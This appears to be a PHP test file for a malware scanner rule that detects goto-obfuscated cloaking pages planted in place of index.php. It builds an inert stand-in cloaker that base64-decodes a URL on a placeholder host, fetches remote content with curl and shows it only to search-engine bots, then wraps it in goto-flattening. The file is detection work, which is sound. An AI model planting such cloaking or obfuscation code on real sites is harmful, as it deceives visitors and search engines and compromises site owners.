<?php
/**
 * Goto-scrambled cloaking pages that replaced index.php are found (SERV-71).
 *
 * Two replaced index.php files (8 KB and 22 KB) were missed by 4.40.1. They
 * gave visitors an empty page and search engines a full one. Both were
 * flattened with goto (7 and 245 jumps), fetched a page with curl_exec and
 * file_get_contents, decoded base64 and read the query string; one also had
 * eval. Their exact hashes went in with SERV-70; this is the behaviour rule,
 * the same in the scan and the monitor. Synthetic and inert: the address is
 * .invalid and the stand-in is never run.
 */

require_once __DIR__ . '/assert.php';
$ctx = require __DIR__ . '/bootstrap.php';
require_once __DIR__ . '/engines.php';
$R = '/home/a/public_html/';
$flat = function (int $n, string $body): string {
    $o = "<?php\ngoto L0;\n";
    for ($i = 0; $i < $n; $i++) { $o .= "L" . ($i + 1) . ":\n\$s$i = $i;\ngoto L" . ($i + 2) . ";\nL$i:\ngoto L" . ($i + 1) . ";\n"; }
    return $o . "L" . ($n + 1) . ":\n" . $body . "\n";
};
$cloak = "\$q = \$_SERVER['QUERY_STRING'];\n\$u = base64_decode('aHR0cDovL2V4YW1wbGUuaW52YWxpZC8=') . \$q;\n"
       . "\$c = curl_init(\$u); curl_setopt(\$c, CURLOPT_RETURNTRANSFER, 1); \$p = curl_exec(\$c);\n"
       . "if (!\$p) { \$p = file_get_contents(\$u); }\nif (stripos(\$_SERVER['HTTP_USER_AGENT'], 'bot') !== false) { echo \$p; }\n";
t_engines($ctx, [
    ['goto-flattened cloaker, 7 jumps', $R . 'index.php', $flat(3, $cloak), 'goto_cloaker', 'critical'],
    ['the same in a sub-site index.php', $R . 'blog/index.php', $flat(40, $cloak), 'goto_cloaker', 'critical'],
    ['the same logic without goto', $R . 'feed.php', "<?php\n" . $cloak, null, null],
    ['goto-heavy parser with no fetch', $R . 'lib/parser.php', $flat(10, "\$x = base64_decode(\$_GET['a'] ?? '');\necho strlen(\$x);\n"), null, null],
]);
